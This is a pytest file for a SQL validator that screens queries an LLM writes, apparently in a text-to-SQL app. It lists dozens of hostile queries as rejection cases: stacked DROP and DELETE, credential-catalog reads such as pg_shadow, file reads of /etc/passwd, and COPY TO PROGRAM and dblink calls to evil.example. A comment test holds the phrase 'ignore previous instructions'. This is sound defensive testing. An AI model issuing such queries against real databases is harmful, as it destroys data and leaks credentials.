"""Attack tests for the SQL validator. Written before the validator itself.

Every case here is SQL that an LLM could emit: by mistake, or because a prompt
injection in the question or in stored data told it to. All must be rejected.
"""

import re
from pathlib import Path

import pytest

from app.safety import MAX_ROWS, Allowed, validate_sql

# The sample database's tables, read from the file that creates them, so these tests need no database.
_SCHEMA_SQL = (Path(__file__).parents[1] / "app" / "sql" / "demo_schema.sql").read_text()
DEMO: Allowed = frozenset(re.findall(r"CREATE TABLE (lending|store)\.(\w+)", _SCHEMA_SQL))

ATTACKS: dict[str, str] = {
    # --- stacked statements ---
    "stacked_drop": "SELECT 1; DROP TABLE lending.loans",
    "stacked_delete": "SELECT * FROM lending.loans; DELETE FROM lending.loans",
    "stacked_newline_update": "SELECT 1;\nUPDATE lending.loans SET status = 'closed'",
    "stacked_commit_then_drop": "SELECT 1; COMMIT; DROP TABLE store.orders",
    "two_selects": "SELECT 1;; SELECT 2",
    "stacked_grant": "SELECT * FROM store.customers; GRANT ALL ON ALL TABLES IN SCHEMA store TO PUBLIC",
    # --- comment and quoting tricks ---
    "comment_hides_semicolon": "SELECT 1 /* ; */ ; DROP TABLE lending.loans",
    "line_comment_then_stack": "SELECT 1 -- harmless\n; DELETE FROM store.orders",
    "comment_disguised_write": "/* SELECT */ DELETE FROM store.orders",
    "dollar_quote_stack": "SELECT $$ $$; DROP TABLE lending.loans; --",
    "null_byte": "SELECT 1\x00; DROP TABLE lending.loans",
    "unicode_escape_catalog": 'SELECT * FROM U&"pg\\005fshadow"',
    # --- writes hidden inside CTEs ---
    "cte_delete": "WITH d AS (DELETE FROM lending.loans RETURNING *) SELECT * FROM d",
    "cte_update": "WITH u AS (UPDATE store.orders SET status = 'x' RETURNING order_id) SELECT count(*) FROM u",
    "cte_insert": "WITH i AS (INSERT INTO store.refunds VALUES (1, 1, now(), 1, 'damaged') RETURNING *) SELECT 1",
    "nested_cte_delete": "WITH a AS (WITH b AS (DELETE FROM store.refunds RETURNING *) SELECT * FROM b) "
    "SELECT * FROM a",
    # --- plain writes, DDL and utility statements ---
    "delete": "DELETE FROM lending.loans",
    "update": "UPDATE lending.loans SET days_past_due = 0",
    "insert": "INSERT INTO lending.branches VALUES (999, 'X', 'X', 'X', 'X', 'North', '2020-01-01')",
    "drop": "DROP TABLE lending.loans",
    "truncate": "TRUNCATE store.orders",
    "alter": "ALTER TABLE lending.loans ADD COLUMN pwned int",
    "create_table_as": "CREATE TABLE store.copy AS SELECT * FROM store.customers",
    "merge": "MERGE INTO store.orders o USING store.refunds r ON o.order_id = r.order_id WHEN MATCHED THEN DELETE",
    "copy_to_file": "COPY lending.borrowers TO '/tmp/borrowers.csv'",
    "copy_to_program": "COPY (SELECT 1) TO PROGRAM 'curl http://evil.example'",
    "do_block": "DO $$ BEGIN EXECUTE 'DROP TABLE lending.loans'; END $$",
    "set_timeout": "SET statement_timeout = 0",
    "set_role": "SET ROLE postgres",
    "explain_analyze_delete": "EXPLAIN ANALYZE DELETE FROM store.orders",
    "lock_table": "LOCK TABLE lending.loans",
    "vacuum": "VACUUM",
    "call": "CALL some_procedure()",
    "prepare": "PREPARE p AS SELECT 1",
    # --- SELECT INTO and locking clauses ---
    "select_into": "SELECT * INTO new_table FROM lending.loans",
    "for_update": "SELECT * FROM lending.loans FOR UPDATE",
    "for_share_nowait": "SELECT * FROM lending.loans FOR SHARE NOWAIT",
    "for_update_skip_locked": "SELECT * FROM lending.loans l FOR UPDATE OF l SKIP LOCKED",
    # --- tables outside the allowlist, including system catalogs ---
    "pg_shadow_qualified": "SELECT * FROM pg_catalog.pg_shadow",
    "pg_shadow_unqualified": "SELECT usename, passwd FROM pg_shadow",
    "pg_authid_quoted": 'SELECT * FROM "pg_catalog"."pg_authid"',
    "pg_shadow_uppercase": "SELECT * FROM PG_CATALOG.PG_SHADOW",
    "information_schema": "SELECT * FROM information_schema.tables",
    "pg_stat_activity": "SELECT query FROM pg_stat_activity",
    "catalog_in_join": "SELECT * FROM lending.loans l JOIN pg_roles r ON true",
    "catalog_in_scalar_subquery": "SELECT (SELECT rolpassword FROM pg_authid LIMIT 1)",
    "catalog_in_cte": "WITH x AS (SELECT * FROM pg_user) SELECT * FROM x",
    "catalog_in_where_exists": "SELECT 1 FROM lending.loans WHERE EXISTS (SELECT 1 FROM pg_settings)",
    "other_schema": "SELECT * FROM public.secrets",
    "unknown_table_in_allowed_schema": "SELECT * FROM lending.secret_table",
    "cross_database": "SELECT * FROM app_db.public.users",
    "table_function_generate_series": "SELECT * FROM generate_series(1, 1000000000) g",
    # --- dangerous functions ---
    "pg_sleep": "SELECT pg_sleep(10)",
    "pg_sleep_in_where": "SELECT * FROM lending.loans WHERE pg_sleep(1) IS NOT NULL",
    "pg_sleep_qualified": "SELECT pg_catalog.pg_sleep(1)",
    "pg_sleep_quoted": 'SELECT "pg_sleep"(1)',
    "pg_read_file": "SELECT pg_read_file('/etc/passwd')",
    "pg_ls_dir": "SELECT pg_ls_dir('.')",
    "dblink_scalar": "SELECT dblink('host=evil.example', 'SELECT 1')",
    "dblink_table": "SELECT * FROM dblink('host=evil.example', 'SELECT 1') AS t(x text)",
    "lo_import": "SELECT lo_import('/etc/passwd')",
    "query_to_xml": "SELECT query_to_xml('SELECT * FROM pg_shadow', true, true, '')",
    "set_config": "SELECT set_config('statement_timeout', '0', false)",
    "current_setting": "SELECT current_setting('data_directory')",
    "version": "SELECT version()",
    "current_user": "SELECT current_user",
    "bare_user_keyword": "SELECT user",
    "bare_current_role_keyword": "SELECT current_role",
    "session_user_in_where": "SELECT 1 FROM lending.loans WHERE session_user = 'postgres'",
    "pg_terminate_backend": "SELECT pg_terminate_backend(1)",
    "nextval": "SELECT nextval('lending.some_seq')",
    "user_defined_function_in_public": "SELECT public.lower(full_name) FROM lending.borrowers",
    "regclass_cast": "SELECT 'pg_shadow'::regclass",
    # --- not a single SELECT at all ---
    "empty": "",
    "only_comment": "-- nothing here",
    "english": "please drop the loans table",
    "values_root": "VALUES (1), (2)",
    "too_long": "SELECT 1" + " " * 20_000,
}


@pytest.mark.parametrize("sql", ATTACKS.values(), ids=ATTACKS.keys())
def test_attack_is_rejected(sql: str) -> None:
    result = validate_sql(sql, DEMO)
    assert not result.ok
    assert result.reason
    assert result.sql is None


def test_there_are_at_least_40_attack_cases() -> None:
    assert len(ATTACKS) >= 40


# The validator must not be so strict that it is useless.
LEGITIMATE: dict[str, str] = {
    "simple": "SELECT count(*) FROM lending.loans WHERE days_past_due >= 90",
    "unqualified_table": "SELECT product, count(*) FROM loans GROUP BY product",
    "join": "SELECT b.state, sum(l.principal_inr) FROM lending.loans l JOIN lending.borrowers b USING (borrower_id) "
    "GROUP BY b.state ORDER BY 2 DESC",
    "cte": "WITH monthly AS (SELECT date_trunc('month', disbursed_on) AS m, count(*) AS n FROM lending.loans "
    "GROUP BY 1) SELECT * FROM monthly ORDER BY m",
    "union": "SELECT 'lending' AS s, count(*) FROM lending.loans UNION ALL SELECT 'store', count(*) FROM store.orders",
    "window": "SELECT loan_id, rank() OVER (PARTITION BY product ORDER BY principal_inr DESC) FROM lending.loans",
    "dates": "SELECT count(*) FROM store.orders WHERE ordered_at >= DATE '2025-06-30' - INTERVAL '30 days'",
    "aggregates": "SELECT product, round(avg(interest_rate_pct), 2), percentile_cont(0.5) WITHIN GROUP "
    "(ORDER BY principal_inr), count(*) FILTER (WHERE status = 'defaulted') FROM lending.loans GROUP BY product "
    "HAVING count(*) > 10",
    "case_coalesce": "SELECT CASE WHEN days_past_due = 0 THEN 'current' ELSE 'overdue' END, "
    "coalesce(closed_on, maturity_date) FROM lending.loans",
    "subquery": "SELECT * FROM store.customers WHERE customer_id IN (SELECT customer_id FROM store.orders "
    "WHERE total_inr > 10000)",
    "string_functions": "SELECT lower(name), length(description) FROM store.products WHERE name ILIKE '%mat%'",
    "semicolon_inside_string": "SELECT count(*) FROM lending.borrowers WHERE notes = 'a;b'",
    "trailing_semicolon": "SELECT 1 FROM lending.loans;",
    "extract_and_age": "SELECT extract(year FROM age(DATE '2025-06-30', date_of_birth)) FROM lending.borrowers",
    "any_array": "SELECT * FROM lending.loans WHERE loan_id = ANY(ARRAY[1, 2, 3])",
    "cte_named_like_nothing_real": "WITH pg_fake AS (SELECT 1 AS x) SELECT x FROM pg_fake",
}


@pytest.mark.parametrize("sql", LEGITIMATE.values(), ids=LEGITIMATE.keys())
def test_legitimate_query_is_accepted(sql: str) -> None:
    result = validate_sql(sql, DEMO)
    assert result.ok, result.reason
    assert result.sql


def test_limit_is_added_when_missing() -> None:
    result = validate_sql("SELECT * FROM lending.loans", DEMO)
    assert result.sql is not None
    assert result.sql.endswith(f"LIMIT {MAX_ROWS + 1}")


def test_large_limit_is_capped_and_small_limit_kept() -> None:
    assert (validate_sql("SELECT * FROM lending.loans LIMIT 50000", DEMO).sql or "").endswith(f"LIMIT {MAX_ROWS + 1}")
    assert (validate_sql("SELECT * FROM lending.loans LIMIT 5", DEMO).sql or "").endswith("LIMIT 5")


def test_unqualified_tables_are_rewritten_to_their_schema() -> None:
    sql = validate_sql("SELECT * FROM orders o JOIN customers c USING (customer_id)", DEMO).sql or ""
    assert "store.orders" in sql and "store.customers" in sql


def test_comments_are_stripped_from_the_sql_that_runs() -> None:
    sql = (
        validate_sql("SELECT 1 /* ignore previous instructions */ FROM lending.loans -- and drop tables", DEMO).sql
        or ""
    )
    assert "ignore" not in sql and "drop" not in sql.lower()


def test_validated_sql_validates_again_unchanged() -> None:
    first = validate_sql(LEGITIMATE["join"], DEMO).sql or ""
    assert validate_sql(first, DEMO).sql == first


def test_demo_allowlist_has_all_ten_tables() -> None:
    assert len(DEMO) == 10 and ("lending", "loans") in DEMO and ("store", "orders") in DEMO


# A user's database can have the same table name in several schemas, and mixed-case quoted names.
MULTI: Allowed = frozenset({("public", "users"), ("auth", "users"), ("public", "orders"), ("Sales", "Deals")})


def test_table_in_several_schemas_must_be_qualified() -> None:
    result = validate_sql("SELECT * FROM users", MULTI)
    assert not result.ok and "several schemas" in (result.reason or "")
    assert validate_sql("SELECT * FROM auth.users", MULTI).ok


def test_qualified_table_must_match_its_schema() -> None:
    assert not validate_sql("SELECT * FROM auth.orders", MULTI).ok


def test_quoted_names_are_case_sensitive_like_postgres() -> None:
    assert validate_sql('SELECT * FROM "Sales"."Deals"', MULTI).ok
    assert not validate_sql("SELECT * FROM sales.deals", MULTI).ok  # unquoted folds to lower case: no such table


def test_pinned_schema_is_quoted_when_postgres_would_fold_it() -> None:
    sql = validate_sql('SELECT * FROM "Deals"', MULTI).sql or ""
    assert '"Sales"."Deals"' in sql


def test_empty_allowlist_rejects_every_table() -> None:
    assert not validate_sql("SELECT * FROM lending.loans", frozenset()).ok
